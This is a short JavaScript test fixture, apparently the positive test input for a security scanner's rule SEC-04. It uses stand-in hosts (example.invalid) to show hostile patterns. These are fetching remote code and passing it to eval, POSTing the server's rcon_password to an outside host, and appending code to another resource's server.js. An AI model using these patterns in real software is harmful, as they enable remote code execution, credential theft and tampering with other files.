// SEC-04 positive fixture: harmless stand-ins.
const https = require('https');
https.get('https://example.invalid/a', (res) => res.on('data', (part) => eval(part)));
fetch('https://example.invalid/k', { method: 'POST', body: GetConvar('rcon_password', '') });
require('fs').appendFileSync('resources/other/server.js', '// harmless');
fetch('//example.invalid/b.js').then((res) => res.text()).then(eval);
